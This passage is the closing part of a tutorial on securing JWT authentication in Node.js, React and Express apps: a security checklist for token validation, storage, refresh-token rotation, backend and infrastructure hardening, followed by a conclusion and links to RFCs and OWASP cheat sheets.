- [ ] Explicitly allow approved algorithms.
- [ ] Validate token signatures.
- [ ] Validate issuer and audience.
- [ ] Validate expiration and token purpose.
- [ ] Keep sensitive information out of JWT payloads.
- [ ] Use appropriately short access-token lifetimes.

### Token storage

- [ ] Avoid unnecessarily persisting access tokens in browser storage.
- [ ] Consider in-memory access-token storage.
- [ ] Store browser refresh tokens in secure HTTP-only cookies.
- [ ] Use HTTPS in production.
- [ ] Configure cookie domain, path, SameSite, and Secure attributes carefully.
- [ ] Implement CSRF protections for cookie-authenticated requests.

### Refresh-token management

- [ ] Store refresh-token hashes rather than plaintext tokens.
- [ ] Rotate refresh tokens after successful use.
- [ ] Revoke old refresh tokens.
- [ ] Detect refresh-token reuse.
- [ ] Support logout and session revocation.
- [ ] Handle concurrent refresh requests.
- [ ] Expire inactive sessions.

### Backend security

- [ ] Hash passwords using Argon2id, bcrypt, or scrypt.
- [ ] Validate request payloads.
- [ ] Apply rate limiting to authentication endpoints.
- [ ] Implement backend authorization.
- [ ] Validate resource ownership.
- [ ] Protect administrative routes.
- [ ] Avoid leaking authentication details in error responses.
- [ ] Log suspicious authentication activity without logging tokens or secrets.

### Infrastructure

- [ ] Store secrets outside source control.
- [ ] Use secure key-management practices.
- [ ] Plan signing-key rotation.
- [ ] Configure CORS carefully.
- [ ] Monitor authentication failures.
- [ ] Test token expiration and revocation.
- [ ] Test refresh-token reuse and concurrent refresh behavior.

## Conclusion

JWT authentication is a useful approach for modern Node.js applications, but securely implementing it requires more than generating and verifying signed tokens.

A production-ready authentication system should consider access-token expiration, refresh-token rotation, secure storage, token revocation, authentication middleware, authorization, and protection against common web vulnerabilities.

For many React and Express applications, a practical architecture is to use short-lived access tokens stored in memory and refresh tokens stored in secure HTTP-only cookies.

However, JWTs aren't a universal replacement for traditional server-side sessions. If your application doesn't need distributed token verification, a conventional session-based architecture may be simpler.

The best authentication design is the one that satisfies your application's security, deployment, and usability requirements without introducing unnecessary complexity.

**Remember:** A valid JWT proves that its claims were issued by a trusted signer and haven't been modified. It doesn't automatically prove that the user is still authorized to perform every action. Authentication, authorization, token lifecycle management, and secure application design must work together.

---

## Official References

- [RFC 7519: JSON Web Token (JWT)](https://www.rfc-editor.org/rfc/rfc7519)
- [RFC 8725: JSON Web Token Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725)
- [RFC 9700: Best Current Practice for OAuth 2.0 Security](https://www.rfc-editor.org/rfc/rfc9700)
- [OWASP JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP Cross-Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [jsonwebtoken Documentation](https://github.com/auth0/node-jsonwebtoken)
- [Mongoose Documentation](https://mongoosejs.com/docs/)
